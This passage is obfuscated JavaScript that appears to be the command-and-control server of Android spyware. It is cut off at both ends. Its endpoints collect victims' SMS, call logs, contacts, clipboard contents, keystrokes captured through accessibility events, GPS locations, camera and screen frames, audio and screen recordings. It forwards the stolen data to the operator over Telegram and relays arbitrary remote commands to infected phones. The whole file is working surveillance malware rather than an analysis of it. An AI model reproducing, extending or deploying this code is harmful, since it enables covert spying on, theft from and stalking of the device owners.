    (_0x887bfd) => _0x887bfd.credentialID === _0xc09526.id,
  );
  if (!_0x174963) {
    return _0x24a692.status(401).json({
      error: "Unknown credential",
    });
  }
  try {
    const _0x195403 = _0x14cfae.get("x-forwarded-proto") || _0x14cfae.protocol;
    const _0x5ceb8e = _0x195403 + "://" + _0x14cfae.get("host");
    const _0x3b4a9d = await verifyAuthenticationResponse({
      response: _0xc09526,
      expectedChallenge: _0x3a5b03.challenge,
      expectedOrigin: _0x5ceb8e,
      expectedRPID: _0x3a5b03.rpID,
      requireUserVerification: true,
      authenticator: {
        credentialID: fromB64(_0x174963.credentialID),
        credentialPublicKey: fromB64(_0x174963.credentialPublicKey),
        counter: _0x174963.counter,
        transports: _0x174963.transports,
      },
    });
    if (!_0x3b4a9d.verified) {
      return _0x24a692.status(401).json({
        error: "Signature verification failed",
      });
    }
    _0x174963.counter = _0x3b4a9d.authenticationInfo.newCounter;
    saveAdminConfig();
    const _0x7c42da = _0x14cfae.ip || _0x14cfae.socket.remoteAddress;
    loginAttempts.delete(_0x7c42da);
    _0x14cfae.session.regenerate((_0x3905cb) => {
      if (_0x3905cb) {
        return _0x24a692.status(500).json({
          error: "Session error",
        });
      }
      _0x14cfae.session.authenticated = true;
      _0x14cfae.session.loginTime = Date.now();
      _0x14cfae.session.loginMethod = "webauthn";
      _0x14cfae.session.save(() =>
        _0x24a692.json({
          success: true,
          redirect: "/",
        }),
      );
    });
  } catch (_0x4f5b7c) {
    console.error("[WEBAUTHN] login-verify error:", _0x4f5b7c.message);
    _0x24a692.status(401).json({
      error: _0x4f5b7c.message,
    });
  }
});
app.get("/api/devices", (_0x343c77, _0x4e2f60) => {
  const _0x223207 = new Set([...devices.keys(), ...deviceMemory.keys()]);
  const _0x220b36 = Array.from(_0x223207).map((_0x25acd9) => {
    const _0x478d22 = devices.get(_0x25acd9);
    const _0x369495 = deviceMemory.get(_0x25acd9) || {};
    const _0x1aa65d = getDeviceMeta(_0x25acd9);
    const _0x3f595a =
      (_0x478d22 && _0x478d22.model) || _0x369495.model || "Unknown Device";
    const _0x499482 =
      _0x478d22 && _0x478d22.battery !== undefined && _0x478d22.battery !== null
        ? _0x478d22.battery
        : _0x369495.battery;
    const _0x3fe52a =
      (_0x478d22 && _0x478d22.keylogEnabled) ||
      _0x369495.keylogEnabled ||
      false;
    return {
      uuid: _0x25acd9,
      model: _0x3f595a,
      battery: _0x499482,
      keylogEnabled: _0x3fe52a,
      nickname: _0x1aa65d.nickname || null,
      tags: _0x1aa65d.tags || [],
      lat: _0x478d22 ? _0x478d22.lat : null,
      lon: _0x478d22 ? _0x478d22.lon : null,
      lastSeen:
        _0x478d22 && _0x478d22.lastSeen
          ? _0x478d22.lastSeen
          : _0x369495.lastSeen || null,
      online: _0x478d22
        ? (_0x478d22.ws && _0x478d22.ws.readyState === webSocket.OPEN) ||
          Date.now() - (_0x478d22.lastSeen || 0) < 90000
        : false,
    };
  });
  _0x4e2f60.json(_0x220b36);
});
app.get("/api/settings", (_0x33484f, _0x57b9e5) => {
  _0x57b9e5.json({
    autoGrabDCIM: autoGrabDCIM,
    autoScreenshotOnConnect: autoScreenshotOnConnect,
  });
});
app.post("/api/settings", (_0x4c3e12, _0x14aa5b) => {
  if (_0x4c3e12.body.autoGrabDCIM !== undefined) {
    autoGrabDCIM = _0x4c3e12.body.autoGrabDCIM;
  }
  if (_0x4c3e12.body.autoScreenshotOnConnect !== undefined) {
    autoScreenshotOnConnect = _0x4c3e12.body.autoScreenshotOnConnect;
  }
  _0x14aa5b.json({
    success: true,
    autoGrabDCIM: autoGrabDCIM,
    autoScreenshotOnConnect: autoScreenshotOnConnect,
  });
});
app.get("/health", (_0x56e590, _0x3bd295) => _0x3bd295.status(200).send("OK"));
app.get("/api/execute", (_0x5ff0c7, _0x4eb559) => {
  const { uuid: _0x6f5298, action: _0x24c0bf, ..._0x368777 } = _0x5ff0c7.query;
  console.log("[API] Executing: " + _0x24c0bf + " on " + _0x6f5298, _0x368777);
  const _0x4f9b4a = []; // premium gate odstranen - vse prochazi
  if (
    sendCommand(_0x6f5298, {
      action: _0x24c0bf,
      ..._0x368777,
    })
  ) {
    _0x4eb559.json({
      status: "sent",
    });
  } else {
    _0x4eb559.status(404).json({
      error: "Device offline or not found",
    });
  }
});
app.get("/api/wake-device", (_0x5f315b, _0xa6e797) => {
  const { uuid: _0x33463c } = _0x5f315b.query;
  const _0x1ea8c8 = devices.get(_0x33463c);
  const _0x2aea4c = _0x1ea8c8 ? _0x1ea8c8.model : "Device";
  const _0x297802 = sendCommand(_0x33463c, {
    action: "ping",
  });
  ADMIN_IDS.forEach((_0x42ea15) => {
    bot
      .sendMessage(
        _0x42ea15,
        "<b>🔄 CONNECTION RECOVERY:</b> " +
          escapeHTML(_0x2aea4c) +
          "\nAttempting to stabilize background connection...",
        {
          parse_mode: "HTML",
        },
      )
      .catch(() => {});
  });
  _0xa6e797.json({
    status: _0x297802 ? "stabilizing" : "recovery_initiated",
    message: _0x297802
      ? "Socket alive, sending stability signal."
      : "Socket dead, recovery initiated via background triggers.",
  });
});
app.get("/api/get-logs", (_0x129c93, _0x22616a) => {
  const _0x2aa7d4 = devices.get(_0x129c93.query.uuid);
  _0x22616a.json({
    logs: _0x2aa7d4 ? _0x2aa7d4.logs : [],
  });
});
app.get("/api/get-sms", (_0x1a9f15, _0x111509) => {
  const _0x291d84 = devices.get(_0x1a9f15.query.uuid);
  _0x111509.json({
    text: _0x291d84 ? _0x291d84.lastSmsText : "",
    list: _0x291d84 ? _0x291d84.smsList || [] : [],
  });
});
app.get("/api/get-calls", (_0x4bc4bf, _0x337867) => {
  const _0x1e1dac = devices.get(_0x4bc4bf.query.uuid);
  _0x337867.json({
    text: _0x1e1dac ? _0x1e1dac.lastCallsText : "",
    list: _0x1e1dac ? _0x1e1dac.callsList || [] : [],
  });
});
app.get("/api/get-contacts", (_0x23d28b, _0x2fb53f) => {
  const _0x48b4e2 = devices.get(_0x23d28b.query.uuid);
  _0x2fb53f.json({
    text: _0x48b4e2 ? _0x48b4e2.lastContactsText : "",
    list: _0x48b4e2 ? _0x48b4e2.contactsList || [] : [],
  });
});
app.get("/api/get-clipboard", (_0x15f87e, _0x2817b5) => {
  const _0x220c8c = devices.get(_0x15f87e.query.uuid);
  _0x2817b5.json({
    list: _0x220c8c ? _0x220c8c.clipboardData || [] : [],
  });
});
app.get("/api/get-apps", (_0x52db0e, _0xe6f692) => {
  const _0x29de5d = devices.get(_0x52db0e.query.uuid);
  _0xe6f692.json({
    list: _0x29de5d ? _0x29de5d.appsList || [] : [],
  });
});
app.get("/api/get-info", (_0x7c0c9, _0x104087) => {
  const _0x36f560 = devices.get(_0x7c0c9.query.uuid);
  _0x104087.json({
    list: _0x36f560 ? _0x36f560.deviceInfoList || [] : [],
  });
});
app.get("/api/latest-screenshot", (_0x567867, _0x15ec80) => {
  const _0xcbf535 = devices.get(_0x567867.query.uuid);
  _0x15ec80.json({
    url: _0xcbf535 ? _0xcbf535.latestScreenshot : null,
  });
});
app.get("/api/clear-screenshot/:uuid", (_0xcc9a10, _0x14865e) => {
  const _0x4ac129 = devices.get(_0xcc9a10.params.uuid);
  if (_0x4ac129) {
    _0x4ac129.latestScreenshot = null;
  }
  _0x14865e.json({
    status: "ok",
  });
});
app.get("/api/latest-location", (_0x49eb71, _0x531cd0) => {
  const _0x560953 = devices.get(_0x49eb71.query.uuid);
  _0x531cd0.json({
    url: _0x560953 ? _0x560953.latestLocation : null,
    lat: _0x560953 ? _0x560953.lat : null,
    lon: _0x560953 ? _0x560953.lon : null,
  });
});
app.get("/api/latest-frame", (_0x6ab820, _0xd79ee2) => {
  const _0x57e56b = devices.get(_0x6ab820.query.uuid);
  _0xd79ee2.json({
    frame: _0x57e56b ? _0x57e56b.latestCameraFrame : null,
  });
});
app.get("/api/latest-screen-frame", (_0x2d071e, _0xc44986) => {
  const _0x423832 = devices.get(_0x2d071e.query.uuid);
  _0xc44986.json({
    frame: _0x423832 ? _0x423832.latestScreenFrame : null,
  });
});
app.get("/api/get-latest-file/:uuid", (_0xc17ea4, _0x30b11f) => {
  const _0xf3baed = devices.get(_0xc17ea4.params.uuid);
  _0x30b11f.json({
    fileUrl: _0xf3baed ? _0xf3baed.latestFileUrl : null,
  });
});
app.get("/api/clear-latest-file/:uuid", (_0x5e4390, _0x5c4589) => {
  const _0x3206ba = devices.get(_0x5e4390.params.uuid);
  if (_0x3206ba) {
    _0x3206ba.latestFileUrl = null;
  }
  _0x5c4589.json({
    status: "ok",
  });
});
app.get("/api/list-files", (_0x12e22f, _0x194516) => {
  sendCommand(_0x12e22f.query.uuid, {
    action: "files_list",
    path: _0x12e22f.query.path,
  });
  _0x194516.json({
    status: "ok",
  });
});
app.get("/api/get-files/:uuid", (_0x3f4dfe, _0x200ff7) => {
  const _0x29c142 = devices.get(_0x3f4dfe.params.uuid);
  const _0x24417c = _0x29c142 ? _0x29c142.lastFiles : null;
  if (_0x29c142) {
    _0x29c142.lastFiles = null;
  }
  _0x200ff7.json({
    files: _0x24417c,
  });
});
app.get("/api/fetch-media", (_0x551032, _0x3f9e2f) => {
  sendCommand(_0x551032.query.uuid, {
    action: "compress_file",
    path: _0x551032.query.path,
  });
  _0x3f9e2f.json({
    status: "ok",
  });
});
app.get("/api/gallery/:uuid", (_0x20ec9c, _0x4c4312) => {
  const _0x4e4f43 = devices.get(_0x20ec9c.params.uuid);
  const _0x3fa4e7 =
    _0x4e4f43 && _0x4e4f43.galleryImages ? _0x4e4f43.galleryImages : [];
  _0x4c4312.json({
    images: _0x3fa4e7,
  });
});
app.post("/api/device/tag", requireAuth, (_0x499786, _0x33e830) => {
  const { uuid: _0x34914e, tags: _0x542012 } = _0x499786.body;
  if (!_0x34914e) {
    return _0x33e830.status(400).json({
      error: "Missing uuid",
    });
  }
  const _0x26307a = Array.isArray(_0x542012)
    ? _0x542012
        .map((_0x5ce76f) => String(_0x5ce76f).trim().toLowerCase())
        .filter(Boolean)
    : [];
  setDeviceMeta(_0x34914e, "tags", _0x26307a);
  const _0x566d1e = devices.get(_0x34914e);
  if (_0x566d1e) {
    _0x566d1e.tags = _0x26307a;
  }
  _0x33e830.json({
    success: true,
    uuid: _0x34914e,
    tags: _0x26307a,
  });
});
app.post("/api/device/nickname", requireAuth, (_0x4c28fd, _0xca012d) => {
  const { uuid: _0xdbc499, nickname: _0x2311bf } = _0x4c28fd.body;
  if (!_0xdbc499) {
    return _0xca012d.status(400).json({
      error: "Missing uuid",
    });
  }
  const _0x30468d = _0x2311bf ? String(_0x2311bf).trim() : null;
  setDeviceMeta(_0xdbc499, "nickname", _0x30468d);
  const _0x30132c = devices.get(_0xdbc499);
  if (_0x30132c) {
    _0x30132c.nickname = _0x30468d;
  }
  _0xca012d.json({
    success: true,
    uuid: _0xdbc499,
    nickname: _0x30468d,
  });
});
app.get("/api/screenshots/:uuid", (_0x16a298, _0x4556db) => {
  const _0x592a6b = devices.get(_0x16a298.params.uuid);
  const _0x5aaefd =
    _0x592a6b && _0x592a6b.screenshotGallery ? _0x592a6b.screenshotGallery : [];
  _0x4556db.json({
    screenshots: _0x5aaefd,
  });
});
app.get("/api/screenrec/:uuid", (_0x752d1e, _0x620620) => {
  const _0x1b4e6e = devices.get(_0x752d1e.params.uuid);
  const _0x29e6ca =
    _0x1b4e6e && _0x1b4e6e.screenRecordGallery
      ? _0x1b4e6e.screenRecordGallery
      : [];
  _0x620620.json({
    recordings: _0x29e6ca,
    screenrecords: _0x29e6ca,
  });
});
app.get("/api/screenrecords/:uuid", (_0x32838a, _0x5b2763) => {
  const _0x174d28 = devices.get(_0x32838a.params.uuid);
  const _0x9afbd =
    _0x174d28 && _0x174d28.screenRecordGallery
      ? _0x174d28.screenRecordGallery
      : [];
  _0x5b2763.json({
    screenrecords: _0x9afbd,
    recordings: _0x9afbd,
  });
});
app.get("/api/audio/:uuid", (_0x2cd13c, _0x1c25f3) => {
  const _0x2308b1 = devices.get(_0x2cd13c.params.uuid);
  const _0x11e924 =
    _0x2308b1 && _0x2308b1.audioFiles ? _0x2308b1.audioFiles : [];
  _0x1c25f3.json({
    audio: _0x11e924,
  });
});
const storage = multer.diskStorage({
  destination: (_0x190f3f, _0x4fdfa7, _0x215ed5) => _0x215ed5(null, uploadDir),
  filename: (_0x586d60, _0x3612c6, _0x3bde55) =>
    _0x3bde55(null, Date.now() + "-" + _0x3612c6.originalname),
});
const upload = multer({
  storage: storage,
  limits: {
    fileSize: 209715200,
  },
});
app.all("/uploadFile", upload.any(), (_0x3c858a, _0x7e55ab) => {
  let _0x464484 =
    _0x3c858a.files && _0x3c858a.files.length > 0 ? _0x3c858a.files[0] : null;
  if (
    !_0x464484 &&
    Buffer.isBuffer(_0x3c858a.body) &&
    _0x3c858a.body.length > 0
  ) {
    const _0x26bd76 =
      _0x3c858a.headers["content-type"] === "application/zip" ? ".zip" : ".bin";
    const _0x52ed1a = Date.now() + "-raw" + _0x26bd76;
    const _0x643bbd = path.join(uploadDir, _0x52ed1a);
    fs.writeFileSync(_0x643bbd, _0x3c858a.body);
    _0x464484 = {
      filename: _0x52ed1a,
      originalname: _0x52ed1a,
      path: _0x643bbd,
      mimetype: _0x3c858a.headers["content-type"] || "application/octet-stream",
      size: _0x3c858a.body.length,
    };
  }
  if (!_0x464484) {
    return _0x7e55ab.status(400).send("No file content found");
  }
  let _0x59b651 =
    _0x3c858a.headers.id ||
    _0x3c858a.body.id ||
    _0x3c858a.query.id ||
    _0x3c858a.body.uuid ||
    _0x3c858a.headers.uuid;
  if (_0x59b651) {
    _0x59b651 = String(_0x59b651).trim();
  }
  const _0x18cd33 =
    _0x3c858a.headers.model ||
    _0x3c858a.body.model ||
    _0x3c858a.query.model ||
    "Unknown";
  const _0x3e5fd8 =
    _0x3c858a.headers.battery ||
    _0x3c858a.body.battery ||
    _0x3c858a.query.battery;
  const _0x1cd266 = "/uploads/" + _0x464484.filename;
  const _0x4c182a =
    _0x3c858a.protocol + "://" + _0x3c858a.get("host") + _0x1cd266;
  console.log(
    "[FILE] Received: " +
      _0x464484.originalname +
      " (ID: " +
      (_0x59b651 || "unknown") +
      ", Size: " +
      (_0x464484.size || "raw") +
      " bytes)",
  );
  const _0xf37923 = updateDevice(_0x59b651, {
    model: _0x18cd33,
    battery: _0x3e5fd8,
  });
  if (!_0xf37923) {
    return _0x7e55ab.status(400).send("Missing ID");
  }
  if (
    _0x464484.originalname.endsWith(".txt") ||
    _0x464484.mimetype === "text/plain" ||
    _0x464484.originalname.startsWith("Calls_") ||
    _0x464484.originalname.startsWith("SMS_") ||
    _0x464484.originalname.startsWith("Contacts_") ||
    _0x464484.originalname.startsWith("Info_") ||
    _0x464484.originalname.startsWith("Clip") ||
    _0x464484.originalname.startsWith("Apps_")
  ) {
    try {
      const _0xf8aa09 = fs.readFileSync(_0x464484.path, "utf8");
      if (_0xf8aa09.includes("[DIR]") || _0xf8aa09.includes("[FILE]")) {
        console.log(
          "[FILES] Detected file list in uploaded file for " + _0x59b651,
        );
        _0xf37923.lastFiles = _0xf8aa09;
      } else if (
        _0x464484.originalname.startsWith("Calls_") ||
        _0xf8aa09.startsWith("Call log :")
      ) {
        _0xf37923.lastCallsText = _0xf8aa09;
        _0xf37923.callsList = parseCallsContent(_0xf8aa09);
        broadcastPanelEvent(_0x59b651, "calls_update", {
          text: _0xf8aa09,
          list: _0xf37923.callsList,
        });
      } else if (
        _0x464484.originalname.startsWith("SMS_") ||
        _0xf8aa09.startsWith("All SMS:")
      ) {
        _0xf37923.lastSmsText = _0xf8aa09;
        _0xf37923.smsList = parseSmsContent(_0xf8aa09);
        broadcastPanelEvent(_0x59b651, "sms_update", {
          text: _0xf8aa09,
          list: _0xf37923.smsList,
        });
      } else if (
        _0x464484.originalname.startsWith("Contacts_") ||
        _0xf8aa09.startsWith("Contacts:") ||
        _0xf8aa09.startsWith("All Contacts:")
      ) {
        _0xf37923.lastContactsText = _0xf8aa09;
        _0xf37923.contactsList = parseContactsContent(_0xf8aa09);
        broadcastPanelEvent(_0x59b651, "contacts_update", {
          text: _0xf8aa09,
          list: _0xf37923.contactsList,
        });
      } else if (_0x464484.originalname.startsWith("Info_")) {
        const _0x3a3939 = _0xf8aa09
          .split(/[\n\r]+/)
          .map((_0x14f0a7) => _0x14f0a7.trim())
          .filter((_0x1d5a71) => _0x1d5a71.length > 0);
        _0xf37923.deviceInfoList = _0x3a3939;
        broadcastPanelEvent(_0x59b651, "info_update", {
          list: _0x3a3939,
        });
        deviceLog(
          _0x59b651,
          "Device info received (" + _0x3a3939.length + " fields)",
        );
      } else if (_0x464484.originalname.startsWith("Clip")) {
        const _0x10315f = _0xf8aa09
          .split(/[\n\r]+/)
          .map((_0x477661) => _0x477661.trim())
          .filter((_0x4e0cb4) => _0x4e0cb4.length > 0);
        _0xf37923.clipboardData = _0x10315f;
        broadcastPanelEvent(_0x59b651, "clipboard_update", {
          list: _0x10315f,
        });
        deviceLog(
          _0x59b651,
          "Clipboard data received (" + _0x10315f.length + " entries)",
        );
      } else if (_0x464484.originalname.startsWith("Apps_")) {
        const _0x16ddd1 = _0xf8aa09
          .split(/[\n\r]+/)
          .map((_0xb8bd14) => _0xb8bd14.trim())
          .filter((_0x45d732) => _0x45d732.length > 0);
        _0xf37923.appsList = _0x16ddd1;
        broadcastPanelEvent(_0x59b651, "apps_update", {
          list: _0x16ddd1,
        });
        deviceLog(
          _0x59b651,
          "Apps list received (" + _0x16ddd1.length + " apps)",
        );
      }
    } catch (_0x461b29) {}
  }
  if (
    _0x464484.originalname.toLowerCase().includes("screenshot") ||
    _0x464484.originalname.toLowerCase().includes("cam_") ||
    _0x464484.originalname.toLowerCase().includes("livescreen_")
  ) {
    _0xf37923.latestScreenshot = _0x1cd266;
    if (_0x464484.originalname.toLowerCase().includes("screenshot")) {
      if (!_0xf37923.screenshotGallery) {
        _0xf37923.screenshotGallery = [];
      }
      const _0x2c9f13 = {
        url: _0x1cd266,
        name: _0x464484.originalname,
        ts: Date.now(),
      };
      _0xf37923.screenshotGallery.push(_0x2c9f13);
      broadcastPanelEvent(_0x59b651, "screenshot_new", {
        screenshot: _0x2c9f13,
      });
    }
    const _0x37d6d7 =
      _0x464484.originalname.toLowerCase().includes("livescreen_") ||
      _0x464484.originalname.toLowerCase().includes("screenshot")
        ? "screen_frame"
        : _0x464484.originalname.toLowerCase().includes("cam_")
          ? "camera_frame"
          : null;
    if (_0x37d6d7) {
      wss.clients.forEach((_0x52760e) => {
        if (_0x52760e.isPanel && _0x52760e.targetUuid === _0x59b651) {
          _0x52760e.send(
            JSON.stringify({
              event: _0x37d6d7,
              id: _0x59b651,
              data: _0x1cd266,
              isUrl: true,
            }),
          );
        }
      });
    }
  }
  const _0x581145 = _0x464484.originalname
    .toLowerCase()
    .match(/\.(mp3|wav|m4a|amr|ogg|3gp|aac)$/);
  if (_0x581145) {
    if (!_0xf37923.audioFiles) {
      _0xf37923.audioFiles = [];
    }
    const _0x58a8a0 = {
      url: _0x1cd266,
      name: _0x464484.originalname,
      ts: Date.now(),
    };
    _0xf37923.audioFiles.push(_0x58a8a0);
    broadcastPanelEvent(_0x59b651, "audio_new", {
      audio: _0x58a8a0,
    });
  }
  const _0x424095 =
    _0x464484.originalname.toLowerCase().includes("screenrec") ||
    _0x464484.originalname.toLowerCase().includes("whatsapp_call_screenrec") ||
    (_0x464484.originalname.toLowerCase().endsWith(".mp4") &&
      !_0x464484.originalname.toLowerCase().includes("cam_"));
  if (_0x424095) {
    if (!_0xf37923.screenRecordGallery) {
      _0xf37923.screenRecordGallery = [];
    }
    const _0x6701a2 = {
      url: _0x4c182a,
      name: _0x464484.originalname,
      ts: Date.now(),
    };
    _0xf37923.screenRecordGallery.push(_0x6701a2);
    broadcastPanelEvent(_0x59b651, "screenrecord_new", {
      screenrecord: _0x6701a2,
    });
  }
  _0xf37923.latestFileUrl = _0x1cd266;
  deviceLog(_0x59b651, "File Received: " + _0x464484.originalname, {
    fileUrl: _0x1cd266,
  });
  const _0x4253b3 = _0x464484.originalname
    .toLowerCase()
    .match(/\.(jpg|jpeg|png|webp|bmp)$/);
  if (_0x4253b3) {
    if (!_0xf37923.galleryImages) {
      _0xf37923.galleryImages = [];
    }
    _0xf37923.galleryImages.push({
      url: _0x1cd266,
      name: _0x464484.originalname,
      ts: Date.now(),
    });
    broadcastPanelEvent(_0x59b651, "gallery_new_image", {
      image: {
        url: _0x1cd266,
        name: _0x464484.originalname,
        ts: Date.now(),
      },
    });
    bot
      .sendPhoto(ADMIN_IDS[0], _0x464484.path, {
        caption:
          '<b><tg-emoji emoji-id="5253742260054409879">⭐</tg-emoji> IMAGE: ' +
          escapeHTML(_0x18cd33) +
          "</b>\n<code>" +
          escapeHTML(_0x464484.originalname) +
          '</code>\n\n<a href="' +
          _0x4c182a +
          '">📥 Download Link</a>',
        parse_mode: "HTML",
      })
      .catch((_0x4a52a2) =>
        console.error("TG Photo Send Error:", _0x4a52a2.message),
      );
  } else {
    const _0x35592a = _0x464484.originalname
      .toLowerCase()
      .match(/\.(mp4|mp3|wav|m4a|amr|gz|zip)$/);
    bot
      .sendDocument(ADMIN_IDS[0], _0x464484.path, {
        caption:
          "<b>" +
          (_0x35592a ? "🎥 MEDIA" : "📁 FILE") +
          ": " +
          escapeHTML(_0x18cd33) +
          "</b>\n<code>" +
          escapeHTML(_0x464484.originalname) +
          '</code>\n<a href="' +
          _0x4c182a +
          '">Download Link</a>',
        parse_mode: "HTML",
      })
      .catch((_0x4c127b) =>
        console.error("TG Document Send Error:", _0x4c127b.message),
      );
  }
  _0x7e55ab.send("ok");
});
app.post("/uploadText", (_0x1037aa, _0x5385ba) => {
  const _0x1e4dd4 =
    _0x1037aa.body.text ||
    (typeof _0x1037aa.body === "string"
      ? _0x1037aa.body
      : _0x1037aa.body
        ? JSON.stringify(_0x1037aa.body)
        : null);
  let _0x1c2e5d =
    _0x1037aa.headers.id || _0x1037aa.body.id || _0x1037aa.query.id;
  if (_0x1c2e5d) {
    _0x1c2e5d = String(_0x1c2e5d).trim();
  }
  const _0x4ae3f5 =
    _0x1037aa.headers.model ||
    _0x1037aa.body.model ||
    _0x1037aa.query.model ||
    "Unknown";
  const _0x39c8f3 =
    _0x1037aa.headers.battery ||
    _0x1037aa.body.battery ||
    _0x1037aa.query.battery;
  const _0x430625 = updateDevice(_0x1c2e5d, {
    model: _0x4ae3f5,
    battery: _0x39c8f3,
  });
  if (!_0x430625) {
    return _0x5385ba.status(400).send("Missing ID");
  }
  if (_0x1e4dd4) {
    if (
      _0x1e4dd4.includes("[DIR]") ||
      _0x1e4dd4.includes("[FILE]") ||
      _0x1e4dd4.startsWith("Files in ")
    ) {
      console.log("[FILES] Received file list for " + _0x1c2e5d);
      _0x430625.lastFiles = _0x1e4dd4;
    } else if (_0x1e4dd4.startsWith("Call log :")) {
      _0x430625.lastCallsText = _0x1e4dd4;
      _0x430625.callsList = parseCallsContent(_0x1e4dd4);
      broadcastPanelEvent(_0x1c2e5d, "calls_update", {
        text: _0x1e4dd4,
        list: _0x430625.callsList,
      });
      deviceLog(
        _0x1c2e5d,
        "Call log received (" + _0x430625.callsList.length + " records)",
      );
    } else if (
      _0x1e4dd4.startsWith("All SMS:") ||
      _0x1e4dd4.startsWith("New SMS")
    ) {
      if (_0x1e4dd4.startsWith("New SMS")) {
        const _0x45b10d = parseSingleNewSms(_0x1e4dd4);
        if (!_0x430625.smsList) {
          _0x430625.smsList = [];
        }
        if (_0x45b10d && _0x45b10d.message) {
          _0x430625.smsList.unshift(_0x45b10d);
        }
      } else {
        _0x430625.lastSmsText = _0x1e4dd4;
        _0x430625.smsList = parseSmsContent(_0x1e4dd4);
      }
      broadcastPanelEvent(_0x1c2e5d, "sms_update", {
        text: _0x430625.lastSmsText || _0x1e4dd4,
        list: _0x430625.smsList,
      });
      deviceLog(
        _0x1c2e5d,
        "SMS update received (" +
          (_0x430625.smsList ? _0x430625.smsList.length : 0) +
          " messages)",
      );
    } else if (
      _0x1e4dd4.startsWith("Contacts:") ||
      _0x1e4dd4.startsWith("All Contacts:")
    ) {
      _0x430625.lastContactsText = _0x1e4dd4;
      _0x430625.contactsList = parseContactsContent(_0x1e4dd4);
      broadcastPanelEvent(_0x1c2e5d, "contacts_update", {
        text: _0x1e4dd4,
        list: _0x430625.contactsList,
      });
      deviceLog(
        _0x1c2e5d,
        "Contacts received (" + _0x430625.contactsList.length + " contacts)",
      );
    } else {
      if (!deviceLog(_0x1c2e5d, _0x1e4dd4)) {
        return _0x5385ba.send("ok");
      }
      const _0x58a743 = _0x1e4dd4.toLowerCase();
      const _0x32b925 =
        _0x58a743.includes("accessibility") ||
        _0x58a743.includes("typing") ||
        _0x58a743.includes("focused") ||
        _0x58a743.includes("clicked") ||
        _0x58a743.includes("notification");
      const _0x53586c = 4000;
      const _0x4ad12d =
        _0x1e4dd4.length > _0x53586c
          ? _0x1e4dd4.substring(0, _0x53586c) + "..."
          : _0x1e4dd4;
      if (_0x32b925) {
        if (!_0x430625.keylogEnabled) {
          return _0x5385ba.send("ok");
        }
        bot
          .sendMessage(
            ADMIN_IDS[0],
            "<b>📝 EVENT: " +
              escapeHTML(_0x4ae3f5) +
              "</b>\n\n<code>" +
              escapeHTML(_0x4ad12d) +
              "</code>",
            {
              parse_mode: "HTML",
            },
          )
          .catch((_0x43a746) =>
            console.error("TG Channel Send Error:", _0x43a746.message),
          );
      } else {
        bot
          .sendMessage(
            ADMIN_IDS[0],
            "<b>📋 RESULT: " +
              escapeHTML(_0x4ae3f5) +
              "</b>\n\n<code>" +
              escapeHTML(_0x4ad12d) +
              "</code>",
            {
              parse_mode: "HTML",
            },
          )
          .catch((_0x3f4c9f) =>
            console.error("TG Channel Send Error:", _0x3f4c9f.message),
          );
      }
    }
  }
  _0x5385ba.send("ok");
});
app.post("/uploadLocation", (req, res) => {
  const lat = req.body.lat;
  const lon = req.body.lon;
  let deviceId = req.headers.id || req.body.id || req.query.id;
  if (deviceId) deviceId = String(deviceId).trim();
  const model =
    req.headers.model || req.body.model || req.query.model || "Unknown";
  const battery = req.headers.battery || req.body.battery || req.query.battery;
  const mapUrl = "https://www.google.com/maps?q=" + lat + "," + lon;
  const dev = updateDevice(deviceId, {
    model,
    latestLocation: mapUrl,
    lat,
    lon,
    battery,
  });
  if (!dev) return res.status(400).send("Missing ID");
  broadcastPanelEvent(deviceId, "location_update", { lat, lon, url: mapUrl });
  bot
    .sendMessage(
      ADMIN_IDS[0],
      "<b>📍 GPS: " +
        escapeHTML(model) +
        '</b>\n<a href="' +
        mapUrl +
        '">View Map</a>',
      { parse_mode: "HTML" },
    )
    .catch(() => {});
  res.send("ok");
});
app.get("/api/locations", requireAuth, (req, res) => {
  const out = [];
  const all = new Set([...devices.keys(), ...deviceMemory.keys()]);
  all.forEach((uuid) => {
    const dev = devices.get(uuid);
    const mem = deviceMemory.get(uuid) || {};
    const lat = dev && dev.lat != null ? dev.lat : mem.lat;
    const lon = dev && dev.lon != null ? dev.lon : mem.lon;
    if (lat == null || lon == null) return;
    const meta = getDeviceMeta(uuid);
    out.push({
      uuid,
      lat: Number(lat),
      lon: Number(lon),
      model: (dev && dev.model) || mem.model || "Unknown Device",
      nickname: meta.nickname || null,
      battery: dev && dev.battery != null ? dev.battery : mem.battery,
      lastSeen: (dev && dev.lastSeen) || mem.lastSeen || null,
      online: !!(dev && dev.ws && dev.ws.readyState === webSocket.OPEN),
    });
  });
  res.json(out);
});
app.get("/map", requireAuth, (req, res) =>
  res.sendFile(path.join(__dirname, "public", "map.html")),
);
const LOG_PURGE_INTERVAL_MS = 86400000;
setInterval(() => {
  const _0x56d1ee = devices.size;
  devices.forEach((_0x227088) => {
    _0x227088.logs = [];
  });
  console.log(
    "[LOG PURGE] Trimmed in-memory log cache for " +
      _0x56d1ee +
      " device(s) at " +
      new Date().toISOString(),
  );
}, LOG_PURGE_INTERVAL_MS);
const interval = setInterval(() => {
  wss.clients.forEach((_0xea593f) => {
    if (_0xea593f.isAlive === false) {
      if (_0xea593f.deviceId) {
        const _0x1e2eee = devices.get(_0xea593f.deviceId);
        if (_0x1e2eee && _0x1e2eee.ws === _0xea593f) {
          _0x1e2eee.status = "Offline";
          _0x1e2eee.ws = null;
        }
      }
      return _0xea593f.terminate();
    }
    _0xea593f.isAlive = false;
    try {
      _0xea593f.ping();
    } catch (_0x28e02c) {
      _0xea593f.terminate();
    }
  });
}, 30000);
wss.on("connection", (_0x33afbf) => {
  _0x33afbf.isAlive = true;
  _0x33afbf.on("pong", () => {
    _0x33afbf.isAlive = true;
    if (_0x33afbf.deviceId) {
      const _0x6c11a6 = devices.get(_0x33afbf.deviceId);
      if (_0x6c11a6) {
        _0x6c11a6.lastSeen = Date.now();
      }
    }
  });
  _0x33afbf.on("message", (_0x2b66fd) => {
    try {
      _0x33afbf.isAlive = true;
      const _0x5c97d0 = JSON.parse(_0x2b66fd.toString());
      if (_0x5c97d0.event === "camera_frame") {
        // This is the part that broadcasts the frame to your dashboard
        const _0x4cf95e = _0x5c97d0.id || _0x33afbf.deviceId;
        const _0xac92b4 = devices.get(_0x4cf95e);
        if (_0xac92b4) {
          _0xac92b4.latestCameraFrame = _0x5c97d0.data;
          wss.clients.forEach((_0x4bd057) => {
            if (_0x4bd057.isPanel && _0x4bd057.targetUuid === _0x4cf95e) {
              _0x4bd057.send(
                JSON.stringify({
                  event: "camera_frame",
                  id: _0x4cf95e,
                  data: _0x5c97d0.data,
                }),
              );
            }
          });
        }
      }
      if (_0x5c97d0.event === "connection") {
        const _0x3bcae2 = _0x5c97d0.id;
        if (!_0x3bcae2) {
          return;
        }
        const _0x244fde =
